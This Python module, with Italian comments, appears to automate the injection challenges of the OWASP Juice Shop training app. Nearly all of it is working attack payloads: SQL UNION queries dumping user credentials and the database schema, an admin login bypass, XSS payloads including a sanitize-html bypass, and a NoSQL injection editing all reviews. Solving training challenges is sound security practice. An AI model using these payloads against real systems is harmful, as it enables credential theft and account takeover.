"""Challenge del gruppo injection (A05 Injection / sqli_union)."""

from __future__ import annotations

import json

from . import trasporto
from .auth import _login_credentials
from .trasporto import (
    _captcha_fields,
    _fresh_user,
    _request,
    _statuses,
    _url,
)


def _search(origin: str, ip: str, timeout: float, query: str) -> str:
    session = trasporto._new_session()
    resp = _request(
        session, "GET", _url(origin, "/rest/products/search", {"q": query}), ip, timeout,
    )
    return _statuses([resp.status_code])


def _ch_injection_sqli_users(origin: str, ip: str, timeout: float) -> str:
    # UNION SELECT sulla ricerca prodotti (10 colonne) per esfiltrare le credenziali.
    query = (
        "qwert')) UNION SELECT id, email, password, '4', '5', '6', '7', '8', '9', '10' "
        "FROM Users--"
    )
    return _search(origin, ip, timeout, query)


def _ch_injection_sqli_schema(origin: str, ip: str, timeout: float) -> str:
    # UNION SELECT su sqlite_master (10 colonne) per leggere lo schema del database.
    query = (
        "qwert')) UNION SELECT sql, '2', '3', '4', '5', '6', '7', '8', '9', '10' "
        "FROM sqlite_master--"
    )
    return _search(origin, ip, timeout, query)


def _ch_injection_sqli_login(origin: str, ip: str, timeout: float) -> str:
    # Login SQL injection sull'email per autenticarsi come amministratore.
    return _login_credentials(origin, ip, timeout, "admin@juice-sh.op'--", "x")


def _ch_injection_xss_client_bypass(origin: str, ip: str, timeout: float) -> str:
    # Payload XSS nell'email passando direttamente da /api/Users (salta la UI).
    session = trasporto._new_session()
    email = '<iframe src="javascript:alert(`xss`)">'
    body = json.dumps({"email": email, "password": "xss"})
    resp = _request(session, "POST", _url(origin, "/api/Users"), ip, timeout, body=body)
    return _statuses([resp.status_code])


def _ch_injection_xss_server_bypass(origin: str, ip: str, timeout: float) -> str:
    # Payload che aggira sanitize-html 1.4.2 sul campo comment del feedback.
    session = trasporto._new_session()
    captcha, captcha_status = _captcha_fields(session, origin, ip, timeout)
    payload: dict[str, object] = {
        "comment": '<<script>Foo</script>iframe src="javascript:alert(`xss`)">',
        "rating": 5,
    }
    payload.update(captcha)
    resp = _request(
        session,
        "POST",
        _url(origin, "/api/Feedbacks"),
        ip,
        timeout,
        body=json.dumps(payload),
    )
    return _statuses([captcha_status, resp.status_code])


def _ch_injection_reviews_nosql(origin: str, ip: str, timeout: float) -> str:
    # NoSQL injection sul filtro PATCH delle recensioni con token utente reale.
    session = trasporto._new_session()
    token, _, codes = _fresh_user(session, origin, ip, timeout, "nosql")
    body = json.dumps({"id": {"$ne": -1}, "message": "NoSQL Injection!"})
    resp = _request(
        session,
        "PATCH",
        _url(origin, "/rest/products/reviews"),
        ip,
        timeout,
        body=body,
        headers={"Authorization": f"Bearer {token}"},
    )
    codes.append(resp.status_code)
    return _statuses(codes)
